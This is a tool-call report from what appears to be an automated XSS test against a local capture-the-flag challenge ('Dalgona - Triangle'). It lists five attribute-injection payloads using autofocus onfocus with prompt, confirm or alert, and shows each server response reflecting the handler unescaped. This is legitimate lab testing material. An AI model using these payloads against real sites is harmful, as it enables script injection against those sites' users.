# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-2
- **Identifier**: attr_injection_onfocus
- **Call ID**: 3KXqd9uFI3rjOzb2BihxpF3Fwqp

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-host: 127.0.0.1:32795
concurrent: 5
delay-seconds: 0
https: "no"
max-body-size: 1600
method: GET
packet: |-
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32795
    User-Agent: Mozilla/5.0
    Accept: */*
paths: |-
    /page?name=%22%20autofocus%20onfocus%3Dprompt(%27X%27%2B%27SS%27)
    /page?name=%22%20autofocus%20onfocus%3Dconfirm(%27X%27%2B%27SS%27)
    /page?name=%22%20autofocus%20onfocus%3Dalert(%27X%27%2B%27SS%27)
    /page?name=%22%20autofocus%20onfocus%3Dprompt(%60XSS%60)
    /page?name=%22%20autofocus%20onfocus%3Dprompt(%27XSSXSS%27)
redirect-times: 0
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [2/5] /page?name=%22%20autofocus%20onfocus%3Dconfirm(%27X%27%2B%27SS%27) -> Status: 200, Size: 1037 bytes
[info] [1/5] /page?name=%22%20autofocus%20onfocus%3Dprompt(%27X%27%2B%27SS%27) -> Status: 200, Size: 1036 bytes
[info] [4/5] /page?name=%22%20autofocus%20onfocus%3Dprompt(%60XSS%60) -> Status: 200, Size: 1033 bytes
[info] [3/5] /page?name=%22%20autofocus%20onfocus%3Dalert(%27X%27%2B%27SS%27) -> Status: 200, Size: 1035 bytes
[info] [5/5] /page?name=%22%20autofocus%20onfocus%3Dprompt(%27XSSXSS%27) -> Status: 200, Size: 1036 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-295202918.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dconfirm(%27X%27%2B%27SS%27)
Status: 200
Size: 1037 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:25:47 GMT
Content-Length: 1037


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=confirm('X'+'SS')">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dprompt(%27X%27%2B%27SS%27)
Status: 200
Size: 1036 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:25:47 GMT
Content-Length: 1036


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=prompt('X'+'SS')">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dprompt(%60XSS%60)
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:25:47 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=prompt(`XSS`)">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dalert(%27X%27%2B%27SS%27)
Status: 200
Size: 1035 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:25:47 GMT
Content-Length: 1035


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=alert('X'+'SS')">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%20autofocus%20onfocus%3Dprompt(%27XSSXSS%27)
Status: 200
Size: 1036 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 10:25:49 GMT
Content-Length: 1036


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="" autofocus onfocus=prompt('XSSXSS')">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /page?name=%22%20autofocus%20onfocus%3Dconfir...   200      1037      
[info] 1      /page?name=%22%20autofocus%20onfocus%3Dprompt...   200      1036      
[info] 4      /page?name=%22%20autofocus%20onfocus%3Dprompt...   200      1033      
[info] 3      /page?name=%22%20autofocus%20onfocus%3Dalert(...   200      1035      
[info] 5      /page?name=%22%20autofocus%20onfocus%3Dprompt...   200      1036      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
